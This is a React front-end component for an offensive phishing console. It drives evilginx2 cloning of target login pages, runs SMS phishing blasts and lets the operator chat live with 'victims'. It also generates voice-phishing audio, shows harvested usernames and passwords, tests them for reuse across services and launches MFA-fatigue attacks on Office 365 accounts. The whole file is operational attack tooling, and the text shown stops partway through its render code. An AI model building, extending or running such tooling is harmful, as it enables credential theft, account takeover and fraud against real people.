import React, { useState, useEffect, useRef } from 'react';
import socket from '../utils/socket';

function Phisher() {
    // --- STATE ---
    const [targetUrl, setTargetUrl] = useState('');
    const [status, setStatus] = useState('idle'); // idle, cloning, active, error
    const [statusMessage, setStatusMessage] = useState('SYSTEM READY');
    const [logs, setLogs] = useState([]);
    const [credentials, setCredentials] = useState([]);
    const [lureUrl, setLureUrl] = useState(null);
    const [showSettings, setShowSettings] = useState(false);
    const [config, setConfig] = useState({ pinggy_token: '', ngrok_token: '' });

    // Config Toggles
    const [vpsMode, setVpsMode] = useState(false);
    const [localMode, setLocalMode] = useState(false);
    const [cloneMode, setCloneMode] = useState(false);
    const [customDomain, setCustomDomain] = useState('');

    // Verification
    const [verifying, setVerifying] = useState(false);
    const [verifyResult, setVerifyResult] = useState(null);

    // UI State
    const [activeTab, setActiveTab] = useState('web'); // 'web', 'smishing', 'puppeteer'

    // Smishing State
    const [smishMsg, setSmishMsg] = useState('Security Alert: Your account invalid. Verify at: {lure}');
    const [smishNumbers, setSmishNumbers] = useState('');
    const [smsProvider, setSmsProvider] = useState('adb'); // adb, twilio, semaphore
    const [smsConfig, setSmsConfig] = useState({ key: '', user: '', sender: '' });

    // Puppeteer State
    const [puppeteerSessions, setPuppeteerSessions] = useState({});
    const [activeVictimSid, setActiveVictimSid] = useState(null);
    const [chatInput, setChatInput] = useState('');

    const logsEndRef = useRef(null);
    const chatEndRef = useRef(null);
    const fileInputRef = useRef(null);

    // --- CHAMELEON STATE (CONTEXT) ---
    const [chameleonData, setChameleonData] = useState(null);
    const [analyzingTarget, setAnalyzingTarget] = useState(false);
    const [templates, setTemplates] = useState({});
    const [loadingTemplates, setLoadingTemplates] = useState(false);

    useEffect(() => {
        fetchPhishTemplates();
    }, []);

    const fetchPhishTemplates = async () => {
        setLoadingTemplates(true);
        try {
            const res = await fetch('/api/phisher/templates');
            const data = await res.json();
            setTemplates(data);
        } catch (e) { console.error("Failed to fetch templates", e); }
        setLoadingTemplates(false);
    };

    const handleSelectTemplate = async (path) => {
        setLogs(prev => [...prev, `[*] Activating template: ${path}...`]);
        try {
            const res = await fetch('/api/phisher/select-template', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ path })
            });
            const data = await res.json();
            if (res.ok) {
                setLureUrl(data.lure_url);
                setLogs(prev => [...prev, `[+] Template activated: ${path}`]);
                setStatus('active');
                setStatusMessage('GALLERY ATTACK ACTIVE');
            } else {
                setLogs(prev => [...prev, `[!] Template failure: ${data.error}`]);
            }
        } catch (e) {
            setLogs(prev => [...prev, `[!] Connection error during activation.`]);
        }
    };

    const handleAnalyzeTarget = async () => {
        if (!targetUrl || targetUrl.length < 5) return;
        setAnalyzingTarget(true);
        try {
            const res = await fetch('/api/chameleon/analyze', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ target: targetUrl })
            });
            const data = await res.json();
            if (data.logo) {
                setChameleonData(data);
                setLogs(prev => [...prev, `[+] CHAMELEON: Detected brand context: ${data.company}`]);
            }
        } catch (e) { console.error(e); }
        setAnalyzingTarget(false);
    };

    // --- VALKYRIE STATE ---
    const [valkyrieVoices, setValkyrieVoices] = useState([]);
    const [valkyrieTemplates, setValkyrieTemplates] = useState({});
    const [valkyrieText, setValkyrieText] = useState("This is the security department calling to verify a suspicious login attempt.");
    const [selectedVoice, setSelectedVoice] = useState("");
    const [selectedTemplate, setSelectedTemplate] = useState("");
    const [audioUrl, setAudioUrl] = useState(null);
    const [generatingAudio, setGeneratingAudio] = useState(false);

    useEffect(() => {
        if (activeTab === 'valkyrie') {
            fetchVoices();
            fetchTemplates();
        }
    }, [activeTab]);

    const fetchVoices = async () => {
        try {
            const res = await fetch('/api/valkyrie/voices');
            const data = await res.json();
            setValkyrieVoices(data);
            if (data.length > 0) setSelectedVoice(data[0].voice_id);
        } catch (e) { console.error(e); }
    };

    const fetchTemplates = async () => {
        try {
            const res = await fetch('/api/valkyrie/templates');
            const data = await res.json();
            // DEBUG: Log template count to UI
            const count = Object.keys(data).length;
            setLogs(prev => [...prev, `[INFO] Valkyrie: Loaded ${count} templates.`]);
            setValkyrieTemplates(data);
        } catch (e) {
            console.error(e);
            setLogs(prev => [...prev, `[ERROR] Valkyrie Template Fetch Failed: ${e.message}`]);
        }
    };

    // Inject Context (Chameleon)
    const handleTemplateSelect = (key) => {
        setSelectedTemplate(key);
        if (key && valkyrieTemplates[key]) {
            let text = valkyrieTemplates[key].text;
            const company = chameleonData ? chameleonData.company : "the company";
            text = text.replace(/{company}/g, company);
            setValkyrieText(text);
        }
    };

    const handleGenerateAudio = async () => {
        setGeneratingAudio(true);
        setLogs(prev => [...prev, `[*] VALKYRIE: Generating audio payload...`]);
        try {
            const res = await fetch('/api/valkyrie/generate', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ text: valkyrieText, voice_id: selectedVoice })
            });
            const data = await res.json();
            if (data.url) {
                setAudioUrl(data.url);
                setLogs(prev => [...prev, `[+] VALKYRIE: Audio generated successfully.`]);
            } else {
                setLogs(prev => [...prev, `[-] VALKYRIE: Generation failed.`]);
            }
        } catch (e) {
            console.error(e);
            setLogs(prev => [...prev, `[-] VALKYRIE: API Error.`]);
        } finally {
            setGeneratingAudio(false);
        }
    };

    // --- EFFECTS ---
    useEffect(() => {
        const fetchCreds = async () => {
            try {
                const res = await fetch('/api/phisher/credentials');
                if (res.ok) {
                    const data = await res.json();
                    setCredentials(data);
                }
            } catch (e) {
                console.error("Poll error", e);
            }
        };

        const fetchSettings = async () => {
            try {
                const res = await fetch('/api/settings');
                if (res.ok) {
                    const data = await res.json();
                    setConfig(prev => ({ ...prev, ...data }));
                }
            } catch (e) {
                console.error("Settings error", e);
            }
        };

        const interval = setInterval(fetchCreds, 3000);
        fetchCreds();
        fetchSettings();

        return () => clearInterval(interval);
    }, []);

    useEffect(() => {
        // Log Handler
        const handleLog = (msg) => {
            const text = typeof msg === 'string' ? msg : (msg.data || JSON.stringify(msg));
            setLogs(prev => {
                const newLogs = [...prev, text];
                if (newLogs.length > 50) return newLogs.slice(newLogs.length - 50);
                return newLogs;
            });

            if (text.includes("Phishing Site Active") || text.includes("PUBLIC PHISHING URL") || text.includes("LURE_URL:") || text.includes("Ngrok URL ACTIVE")) {
                setStatus('active');
                setStatusMessage('SESSION ACTIVE // LISTENING');
                const urlMatch = text.match(/(https?:\/\/[^\s]+)/);
                if (urlMatch) setLureUrl(urlMatch[0]);
            }
            if (logsEndRef.current) logsEndRef.current.scrollIntoView({ behavior: 'smooth' });
        };

        socket.on('log', handleLog);

        // Puppeteer Handlers
        socket.on('puppeteer_victim_joined', (data) => {
            setPuppeteerSessions(prev => ({ ...prev, [data.sid]: data }));
            // Auto-select if first
            setActiveVictimSid(prev => prev || data.sid);
            // Alert
            const audio = new Audio('/notification.mp3'); // Optional
            audio.play().catch(e => { });
        });

        socket.on('puppeteer_victim_left', (data) => {
            setPuppeteerSessions(prev => {
                const newS = { ...prev };
                delete newS[data.sid];
                // If active left, unselect
                if (activeVictimSid === data.sid) setActiveVictimSid(null);
                return newS;
            });
        });

        socket.on('puppeteer_new_msg', (data) => {
            // data: {sid, msg: {from, text, timestamp}}
            setPuppeteerSessions(prev => {
                const session = prev[data.sid];
                if (!session) return prev; // Should have been created on join

                const newLog = [...session.log, data.msg];
                return { ...prev, [data.sid]: { ...session, log: newLog } };
            });
            if (chatEndRef.current) chatEndRef.current.scrollIntoView({ behavior: 'smooth' });
        });

        return () => {
            socket.off('log', handleLog);
            socket.off('puppeteer_victim_joined');
            socket.off('puppeteer_victim_left');
            socket.off('puppeteer_new_msg');
        };
    }, [activeVictimSid]);

    // --- HANDLERS ---
    const saveSettings = async () => {
        try {
            await fetch('/api/settings', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(config)
            });
            setShowSettings(false);
            setLogs(prev => [...prev, `[*] Configuration Saved.`]);
        } catch (e) {
            console.error("Save error", e);
        }
    };

    const handleManualUpload = async (e) => {
        const file = e.target.files[0];
        if (!file) return;

        setLogs(prev => [...prev, `[*] Importing manual lure: ${file.name}...`]);
        const formData = new FormData();
        formData.append('file', file);

        try {
            const response = await fetch('/api/phisher/import-lure', {
                method: 'POST',
                body: formData
            });
            const data = await response.json();
            if (response.ok) {
                setLureUrl(data.lure_url);
                setLogs(prev => [...prev, `[+] manual phish imported: ${data.lure_url}`]);
                setStatus('active');
                setStatusMessage('MANUAL ATTACK ACTIVE');
            } else {
                setLogs(prev => [...prev, `[!] Import failed: ${data.error}`]);
            }
        } catch (error) {
            setLogs(prev => [...prev, `[!] Connection error during import.`]);
        }
    };

    const handleAutoPhish = async () => {
        if (!targetUrl) return;
        setStatus('cloning');
        setStatusMessage('INITIALIZING ATTACK VECTOR...');
        setLureUrl(null);
        setLogs(prev => [...prev, `[*] Initiating Auto-Phish for: ${targetUrl}`]);

        try {
            const response = await fetch('/api/hexstrike/scan', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    tool: 'evilginx2',
                    target: targetUrl,
                    options: `${vpsMode ? '--vps ' : ''}${localMode ? '--local ' : ''}${cloneMode ? '--clone ' : ''}${customDomain ? `--domain ${customDomain}` : ''}`
                }),
            });

            const data = await response.json();
            if (!response.ok) {
                setLogs(prev => [...prev, `[!] Error: ${data.error}`]);
                setStatus('error');
                setStatusMessage('OPERATION FAILED');
            }
        } catch (error) {
            setLogs(prev => [...prev, `[!] Connection Error: ${error.message}`]);
            setStatus('error');
            setStatusMessage('CONNECTION LOST');
        }
    };

    const handleSmishingBlast = async () => {
        if (!smishNumbers || !smishMsg) return;
        setLogs(prev => [...prev, `[*] 📱 Launching SMS Blast (${smsProvider.toUpperCase()})...`]);

        let apiArgs = '';
        if (smsProvider === 'twilio') {
            apiArgs = `--sms-mode twilio --sms-user "${smsConfig.user}" --sms-key "${smsConfig.key}" --sms-sender "${smsConfig.sender}"`;
        } else if (smsProvider === 'semaphore') {
            apiArgs = `--sms-mode semaphore --sms-key "${smsConfig.key}" --sms-sender "${smsConfig.sender}"`;
        } else {
            apiArgs = '--sms-mode adb';
        }

        try {
            await fetch('/api/hexstrike/scan', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    tool: 'evilginx2',
                    target: 'SMISHING_BLAST', // Dummmy target
                    options: `--smish --msg "${smishMsg}" --numbers "${smishNumbers}" ${apiArgs}`
                }),
            });
        } catch (e) {
            setLogs(prev => [...prev, `[!] Smish Error: ${e.message}`]);
        }
    };

    const verifyLure = async () => {
        if (!lureUrl) return;
        setVerifying(true);
        setVerifyResult(null);
        try {
            const res = await fetch('/api/hexstrike/verify-url', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ url: lureUrl })
            });
            const data = await res.json();
            setVerifyResult(data);
        } catch (e) {
            setVerifyResult({ status: 'dead', message: 'Verification service unreachable.' });
        } finally {
            setVerifying(false);
        }
    };

    const sendPuppeteerMsg = () => {
        if (!activeVictimSid || !chatInput.trim()) return;

        socket.emit('puppeteer_admin_send', {
            victim_sid: activeVictimSid,
            text: chatInput
        });
        setChatInput('');
    };

    // --- CERBERUS ---
    const [cerberusResults, setCerberusResults] = useState({});

    const handleCerberusCheck = async (cred, index) => {
        // Mark as checking
        setCerberusResults(prev => ({ ...prev, [index]: { status: 'checking' } }));

        try {
            const res = await fetch('/api/cerberus/check', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username: cred.username, password: cred.password })
            });
            const data = await res.json();
            setCerberusResults(prev => ({ ...prev, [index]: data }));
        } catch (e) {
            setCerberusResults(prev => ({ ...prev, [index]: { error: 'Check Failed' } }));
        }
    };

    // --- ZEUS (MFA FATIGUE) ---
    const [zeusAttacks, setZeusAttacks] = useState({}); // {credIndex: {status: 'running', id: '...'}}

    const handleZeusLaunch = async (cred, index) => {
        if (!window.confirm("WARNING: You are about to launch an active MFA Fatigue attack. This is extremely aggressive. Proceed?")) return;

        try {
            setZeusAttacks(prev => ({ ...prev, [index]: { status: 'starting' } }));
            const res = await fetch('/api/zeus/start', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ username: cred.username, password: cred.password, service: 'Office 365' })
            });
            const data = await res.json();

            if (res.ok) {
                setZeusAttacks(prev => ({ ...prev, [index]: { status: 'running', id: data.id } }));
                setLogs(prev => [...prev, `[⚡] ZEUS: MFA Fatigue Launched on ${cred.username}`]);
            } else {
                setZeusAttacks(prev => ({ ...prev, [index]: { status: 'error' } }));
            }
        } catch (e) {
            console.error(e);
        }
    };

    const handleZeusStop = async (index) => {
        const attack = zeusAttacks[index];
        if (!attack || !attack.id) return;

        try {
            await fetch('/api/zeus/stop', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({ id: attack.id })
            });
            setZeusAttacks(prev => ({ ...prev, [index]: { status: 'stopped' } }));
            setLogs(prev => [...prev, `[+] ZEUS: Attack Stopped.`]);
        } catch (e) { console.error(e); }
    };

    // --- RENDER ---
    return (
        <div className="layout-container cyber-theme" style={{ display: 'flex', height: '100vh', overflow: 'hidden' }}>

            {/* SIDEBAR */}
            <div className="sidebar" style={{ width: '260px', borderRight: '1px solid #333', display: 'flex', flexDirection: 'column', background: '#050505' }}>
                <div style={{ padding: '20px', borderBottom: '1px solid #333', textAlign: 'center' }}>
                    <h2 className="glitch-text" style={{ fontSize: '1.5rem', margin: 0 }}>MISSION CONTROL</h2>
                    <div className="status-indicator" style={{ marginTop: '10px', fontSize: '0.8rem' }}>
                        {status === 'active' ? '● ONLINE' : '○ STANDBY'} - {credentials.length} CAPTURES
                    </div>
                </div>

                <div className="nav-menu" style={{ flex: 1, padding: '20px 0' }}>
                    <div
                        className={`nav-item ${activeTab === 'web' ? 'active' : ''}`}
                        onClick={() => setActiveTab('web')}
                        style={{ padding: '15px 20px', cursor: 'pointer', display: 'flex', alignItems: 'center', gap: '15px', borderLeft: activeTab === 'web' ? '4px solid #00ff9d' : '4px solid transparent', background: activeTab === 'web' ? '#111' : 'transparent' }}
                    >
                        <i className="fas fa-network-wired" style={{ color: activeTab === 'web' ? '#00ff9d' : '#666' }}></i>
                        <span style={{ color: activeTab === 'web' ? '#fff' : '#888', fontWeight: 'bold' }}>WEB_PHISHING</span>
                    </div>

                    <div
                        className={`nav-item ${activeTab === 'smishing' ? 'active' : ''}`}
                        onClick={() => setActiveTab('smishing')}
                        style={{ padding: '15px 20px', cursor: 'pointer', display: 'flex', alignItems: 'center', gap: '15px', borderLeft: activeTab === 'smishing' ? '4px solid #00d2ff' : '4px solid transparent', background: activeTab === 'smishing' ? '#111' : 'transparent' }}
                    >
                        <i className="fas fa-sms" style={{ color: activeTab === 'smishing' ? '#00d2ff' : '#666' }}></i>
                        <span style={{ color: activeTab === 'smishing' ? '#fff' : '#888', fontWeight: 'bold' }}>SMISHING_OPS</span>
                    </div>

                    <div
                        className={`nav-item ${activeTab === 'puppeteer' ? 'active' : ''}`}
                        onClick={() => setActiveTab('puppeteer')}
                        style={{ padding: '15px 20px', cursor: 'pointer', display: 'flex', alignItems: 'center', gap: '15px', borderLeft: activeTab === 'puppeteer' ? '4px solid #ff00ff' : '4px solid transparent', background: activeTab === 'puppeteer' ? '#111' : 'transparent' }}
                    >
                        <i className="fas fa-theater-masks" style={{ color: activeTab === 'puppeteer' ? '#ff00ff' : '#666' }}></i>
                        <span style={{ color: activeTab === 'puppeteer' ? '#fff' : '#888', fontWeight: 'bold' }}>PUPPETEER_GOD</span>
                    </div>

                    <div
                        className={`nav-item ${activeTab === 'valkyrie' ? 'active' : ''}`}
                        onClick={() => setActiveTab('valkyrie')}
                        style={{ padding: '15px 20px', cursor: 'pointer', display: 'flex', alignItems: 'center', gap: '15px', borderLeft: activeTab === 'valkyrie' ? '4px solid #ffbd2e' : '4px solid transparent', background: activeTab === 'valkyrie' ? '#111' : 'transparent' }}
                    >
                        <i className="fas fa-headset" style={{ color: activeTab === 'valkyrie' ? '#ffbd2e' : '#666' }}></i>
                        <span style={{ color: activeTab === 'valkyrie' ? '#fff' : '#888', fontWeight: 'bold' }}>VALKYRIE_VOICE</span>
                    </div>
                </div>
                <div style={{ padding: '20px', borderTop: '1px solid #333' }}>
                    <div style={{ fontSize: '0.7rem', color: '#444' }}>DISSECT-X // v2.0.0-PRO</div>
                </div>
            </div>

            {/* MAIN CONTENT */}
            <div className="main-viewport" style={{ flex: 1, display: 'flex', flexDirection: 'column', background: '#0a0a0a' }}>

                {/* WEB PHISHING VIEW */}
                {activeTab === 'web' && (
                    <div style={{ padding: '30px', height: '100%', overflowY: 'auto' }}>
                        <div style={{ display: 'flex', justifyContent: 'space-between', marginBottom: '20px' }}>
                            <h1 style={{ margin: 0, color: '#00ff9d' }}><i className="fas fa-spider"></i> ACTIVE CAMPAIGN</h1>
                            <button onClick={() => setShowSettings(true)} className="cyber-btn" style={{ fontSize: '0.9rem' }}><i className="fas fa-cog"></i> CONFIG</button>
                        </div>

                        {/* Config Box */}
                        <div className="cyber-card" style={{ padding: '20px' }}>
                            <div className="cyber-input-group" style={{ marginTop: 0 }}>
                                <span className="prompt">root@kali:~$</span>
                                <input
                                    type="text"
                                    className="cyber-input"
                                    placeholder="enter_target_url (e.g. https://bank.com)"
                                    value={targetUrl}
                                    onChange={e => setTargetUrl(e.target.value)}
                                    onBlur={handleAnalyzeTarget} // Auto-analyze on leave
                                />
                                <button
                                    className="cyber-btn"
                                    disabled={status === 'cloning'}
                                    onClick={handleAutoPhish}
                                >
                                    {status === 'cloning' ? 'INITIALIZING...' : 'EXECUTE'}
                                </button>
                                <button
                                    className="cyber-btn"
                                    style={{ background: '#6610f2', border: '1px solid #520dc2' }}
                                    onClick={() => fileInputRef.current.click()}
                                >
                                    UPLOAD MANUAL PHISH
                                </button>
                                <input
                                    type="file"
                                    ref={fileInputRef}
                                    style={{ display: 'none' }}
                                    onChange={handleManualUpload}
                                    accept=".html,.htm"
                                />
                            </div>
                            {chameleonData && (
                                <div style={{ marginTop: '10px', display: 'flex', alignItems: 'center', gap: '10px', padding: '5px 10px', background: 'rgba(255,255,255,0.05)', borderRadius: '4px', borderLeft: '3px solid #00d2ff' }}>
                                    <img src={chameleonData.logo} alt="brand" style={{ width: '24px', height: '24px', borderRadius: '50%' }} />
                                    <span style={{ fontSize: '0.8rem', color: '#ccc' }}>CONTEXT: <span style={{ color: '#00d2ff', fontWeight: 'bold' }}>{chameleonData.company.toUpperCase()}</span> DETECTED</span>
                                    <i className="fas fa-check-circle" style={{ color: '#00ff9d', marginLeft: 'auto' }}></i>
                                </div>
                            )}

                            <button
                                className="cyber-btn"
                                style={{ width: '100%', marginTop: '15px', background: 'rgba(0,51,102,0.3)', color: '#4da6ff', border: '1px solid #003366' }}
                                onClick={async () => {
                                    try {
                                        const res = await fetch('/api/reports/campaign');
                                        const data = await res.json();
                                        if (data.url) window.open(data.url, '_blank');
                                    } catch (e) { alert("Report Generation Failed"); }
                                }}
                            >
                                <i className="fas fa-file-export"></i> GENERATE CAMPAIGN REPORT
                            </button>
                        </div>

                        {/* TEMPLATE GALLERY */}
                        <div className="cyber-card" style={{ marginTop: '20px', padding: '20px' }}>
                            <h3 style={{ color: '#00ff9d', fontSize: '0.9rem', marginBottom: '15px' }}><i className="fas fa-images"></i> PHISH TEMPLATE GALLERY</h3>

                            {Object.keys(templates).length === 0 ? (
                                <div style={{ textAlign: 'center', padding: '20px', color: '#666', border: '1px dashed #333' }}>
                                    {loadingTemplates ? 'SCANNING LIBRARY...' : 'NO TEMPLATES FOUND IN src/web/templates/phisher/'}
                                </div>
                            ) : (
                                Object.entries(templates).map(([category, items]) => (
                                    <div key={category} style={{ marginBottom: '20px' }}>
                                        <div style={{ fontSize: '0.7rem', color: '#4da6ff', borderBottom: '1px solid #003366', paddingBottom: '3px', marginBottom: '10px', fontWeight: 'bold' }}>
                                            {category.toUpperCase()}
                                        </div>
                                        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(auto-fill, minmax(150px, 1fr))', gap: '10px' }}>
                                            {items.map(tpl => (
                                                <div
                                                    key={tpl.path}
                                                    onClick={() => handleSelectTemplate(tpl.path)}
                                                    className="cyber-input"
                                                    style={{
                                                        padding: '10px',
                                                        cursor: 'pointer',
                                                        fontSize: '0.8rem',
                                                        textAlign: 'center',
                                                        background: 'rgba(0,210,255,0.05)',
                                                        transition: 'all 0.2s',
                                                        border: '1px solid #111'
                                                    }}
                                                    onMouseOver={e => e.currentTarget.style.borderColor = '#00d2ff'}
                                                    onMouseOut={e => e.currentTarget.style.borderColor = '#111'}
                                                >
                                                    <i className="fas fa-file-code" style={{ display: 'block', fontSize: '1.5rem', marginBottom: '8px', color: '#00d2ff' }}></i>
                                                    {tpl.name}
                                                </div>
                                            ))}
                                        </div>
                                    </div>
                                ))
                            )}

                            <div style={{ marginTop: '15px', fontSize: '0.7rem', color: '#555', fontStyle: 'italic' }}>
                                <i className="fas fa-info-circle"></i> Add your own .html files to <code>src/web/templates/phisher/[Category]/</code> to see them here.
                            </div>
                        </div>

                        {/* Lure Dashboard */}
                        {lureUrl && (
                            <div className="lure-box cyber-card" style={{ padding: '0', borderColor: config.medusa_enabled ? '#00ff00' : '#00ff9d', background: '#050505', overflow: 'hidden', marginBottom: '20px' }}>
                                <div style={{ background: config.medusa_enabled ? 'rgba(0,255,0,0.1)' : 'rgba(0,255,157,0.1)', padding: '10px 20px', borderBottom: '1px solid #333', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                                    <span style={{ fontSize: '0.8rem', fontWeight: 'bold', color: config.medusa_enabled ? '#00ff00' : '#00ff9d' }}>
                                        <i className="fas fa-satellite-dish"></i> ACTIVE LURE DASHBOARD
                                    </span>
                                    <div className="status-pulse" style={{ width: '8px', height: '8px', borderRadius: '50%', background: '#00ff9d', boxShadow: '0 0 10px #00ff9d' }}></div>
                                </div>

                                <div style={{ display: 'flex', padding: '20px', gap: '20px', flexWrap: 'wrap' }}>
                                    {/* QR Code */}
                                    <div style={{ width: '120px', height: '120px', background: '#fff', padding: '5px', borderRadius: '4px', display: 'flex', alignItems: 'center', justifyContent: 'center', boxShadow: '0 0 15px rgba(0,255,157,0.2)' }}>
                                        <img
                                            src={`https://api.qrserver.com/v1/create-qr-code/?size=150x150&data=${encodeURIComponent(config.medusa_enabled ? `${window.location.origin}/lure/${btoa(lureUrl).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')}` : lureUrl)}`}
                                            alt="QR Code"
                                            style={{ width: '100%', height: '100%' }}
                                        />
                                    </div>

                                    {/* Link and Stats */}
                                    <div style={{ flex: 1, minWidth: '300px', display: 'flex', flexDirection: 'column', justifyContent: 'space-between' }}>
                                        <div>
                                            <div style={{ color: '#888', fontSize: '0.7rem', textTransform: 'uppercase', marginBottom: '5px', letterSpacing: '1px' }}>Public Access URL</div>
                                            <div style={{ display: 'flex', gap: '10px', alignItems: 'center' }}>
                                                <input
                                                    readOnly
                                                    value={config.medusa_enabled ? `${window.location.origin}/lure/${btoa(lureUrl).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')}` : lureUrl}
                                                    style={{ flex: 1, background: '#111', border: '1px solid #333', color: '#ccc', padding: '8px', fontSize: '0.9rem', borderRadius: '4px', fontFamily: 'monospace' }}
                                                />
                                                <button
                                                    className="cyber-btn"
                                                    style={{ padding: '8px 15px', fontSize: '0.8rem', background: config.medusa_enabled ? '#00ff00' : '#00ff9d', color: '#000' }}
                                                    onClick={() => {
                                                        const url = config.medusa_enabled ? `${window.location.origin}/lure/${btoa(lureUrl).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '')}` : lureUrl;
                                                        navigator.clipboard.writeText(url);
                                                        setLogs(prev => [...prev, `[+] Lure URL copied to clipboard.`]);
                                                    }}
                                                >
                                                    COPY
                                                </button>
                                            </div>
                                        </div>

                                        <div style={{ display: 'flex', gap: '30px', marginTop: '15px', alignItems: 'flex-end' }}>
                                            <div className="stat-item">
                                                <div style={{ color: '#666', fontSize: '0.7rem', marginBottom: '2px' }}>CLOAKING</div>
                                                <div style={{ color: config.medusa_enabled ? '#00ff00' : '#ff3333', fontWeight: 'bold', fontSize: '0.9rem' }}>{config.medusa_enabled ? 'ACTIVE (MEDUSA)' : 'DISABLED'}</div>
                                            </div>
                                            <div className="stat-item">
                                                <div style={{ color: '#666', fontSize: '0.7rem', marginBottom: '2px' }}>CAPTURES</div>
                                                <div style={{ color: '#fff', fontWeight: 'bold', fontSize: '1.2rem' }}>{credentials.length}</div>
                                            </div>
                                            <div className="stat-item">
                                                <div style={{ color: '#666', fontSize: '0.7rem', marginBottom: '2px' }}>STATUS</div>
                                                <div style={{ color: '#00ff9d', fontWeight: 'bold', fontSize: '0.9rem' }}>ONLINE</div>
                                            </div>
                                            <button
                                                className="cyber-btn"
                                                style={{ marginLeft: 'auto', padding: '5px 15px', fontSize: '0.7rem', height: 'fit-content', background: '#1a1a1a', border: '1px solid #333' }}
                                                onClick={verifyLure}
                                                disabled={verifying}
                                            >
                                                {verifying ? 'CHECKING...' : 'FORCE VERIFY'}
                                            </button>
                                        </div>
                                    </div>
                                </div>
                                {verifyResult && (
                                    <div style={{ padding: '10px 20px', background: 'rgba(0,0,0,0.3)', borderTop: '1px solid #333', color: verifyResult.status === 'alive' ? '#00ff9d' : '#ff3333', fontSize: '0.8rem' }}>
                                        <i className={`fas fa-${verifyResult.status === 'alive' ? 'check-circle' : 'exclamation-triangle'}`}></i> {verifyResult.message}
                                    </div>
                                )}
                            </div>
                        )}

                        {/* Terminals */}
                        <div style={{ display: 'grid', gridTemplateColumns: '1fr 1fr', gap: '20px', height: '400px' }}>
                            <div className="cyber-terminal" style={{ overflowY: 'auto' }}>
                                <div style={{ borderBottom: '1px solid #333', paddingBottom: '10px', marginBottom: '10px', color: '#666' }}>SYSTEM_LOGS</div>
                                {logs.map((log, i) => (
                                    <div key={i} className="log-line" style={{ color: log.includes('[!]') ? '#ff3333' : (log.includes('[+]') ? '#00ff9d' : '#ccc') }}>
                                        <span className="timestamp">{new Date().toLocaleTimeString()}</span>{log}
                                    </div>
                                ))}
                                <div ref={logsEndRef} />
                            </div>

                            <div className="cyber-card" style={{ display: 'flex', flexDirection: 'column' }}>
                                <div className="cyber-header" style={{ borderBottom: '1px solid #333' }}>
                                    <h3><i className="fas fa-skull"></i> CREDENTIAL_HARVESTER</h3>
                                    <span className="cyber-badge">{credentials.length}</span>
                                </div>
                                <div style={{ flex: 1, overflowY: 'auto', padding: '10px' }}>
                                    {credentials.length === 0 ? (
                                        <div className="empty-state"><i className="fas fa-inbox"></i><p>NO DATA CAPTURED</p></div>
                                    ) : (
                                        credentials.map((cred, i) => (
                                            <div key={i} style={{ background: '#111', padding: '10px', marginBottom: '5px', borderLeft: '3px solid #ffbd2e' }}>
                                                <div style={{ display: 'flex', justifyContent: 'space-between', fontSize: '0.8rem', color: '#666' }}>
                                                    <span>{new Date(cred.timestamp).toLocaleTimeString()}</span>
                                                    <span style={{ color: '#00d2ff' }}>SRC: {cred.source}</span>
                                                </div>
                                                {cred.type === 'credential' ? (
                                                    <div style={{ marginTop: '5px', display: 'flex', justifyContent: 'space-between', alignItems: 'flex-start' }}>
                                                        <div>
                                                            <div style={{ color: '#fff' }}><span style={{ color: '#ffbd2e' }}>U:</span> {cred.username}</div>
                                                            <div style={{ color: '#fff' }}><span style={{ color: '#ffbd2e' }}>P:</span> {cred.password}</div>
                                                        </div>

                                                        <div style={{ textAlign: 'right' }}>
                                                            {!cerberusResults[i] ? (
                                                                <button
                                                                    onClick={() => handleCerberusCheck(cred, i)}
                                                                    className="cyber-btn"
                                                                    style={{ padding: '2px 6px', fontSize: '0.6rem', border: '1px solid #ffbd2e' }}
                                                                >
                                                                    <i className="fas fa-search"></i> CHECK REUSE
                                                                </button>
                                                            ) : cerberusResults[i].status === 'checking' ? (
                                                                <span style={{ fontSize: '0.7rem', color: '#888' }}><i className="fas fa-spin fa-spinner"></i> CHECKING...</span>
                                                            ) : (
                                                                <div style={{ display: 'flex', flexDirection: 'column', gap: '2px', alignItems: 'flex-end' }}>
                                                                    {Object.entries(cerberusResults[i]).map(([target, status]) => (
                                                                        <div key={target} style={{ display: 'flex', gap: '5px', alignItems: 'center' }}>
                                                                            <span style={{ fontSize: '0.6rem', color: status.includes('VALID') ? '#00ff9d' : '#ff3333', border: '1px solid', borderColor: status.includes('VALID') ? '#00ff9d' : '#333', padding: '1px 4px', borderRadius: '2px' }}>
                                                                                {target}: {status}
                                                                            </span>

                                                                            {target === 'Office 365' && status.includes('VALID') && (
                                                                                <>
                                                                                    {zeusAttacks[i]?.status === 'running' ? (
                                                                                        <button
                                                                                            onClick={() => handleZeusStop(i)}
                                                                                            className="cyber-btn"
                                                                                            style={{ background: '#ff3333', color: '#fff', fontSize: '0.6rem', padding: '2px 5px', marginLeft: '5px', animation: 'pulse 1s infinite' }}
                                                                                        >
                                                                                            STOP ZEUS ⚡
                                                                                        </button>
                                                                                    ) : (
                                                                                        <button
                                                                                            onClick={() => handleZeusLaunch(cred, i)}
                                                                                            className="cyber-btn"
                                                                                            style={{ background: '#ff3333', color: '#000', fontSize: '0.6rem', padding: '2px 5px', marginLeft: '5px' }}
                                                                                        >
                                                                                            LAUNCH ZEUS ⚡
                                                                                        </button>
                                                                                    )}
                                                                                </>
                                                                            )}
                                                                        </div>
                                                                    ))}
                                                                </div>
                                                            )}
                                                        </div>
                                                    </div>
                                                ) : (
                                                    <div style={{ color: '#aaa', fontStyle: 'italic', marginTop: '5px' }}>{cred.data}</div>
                                                )}
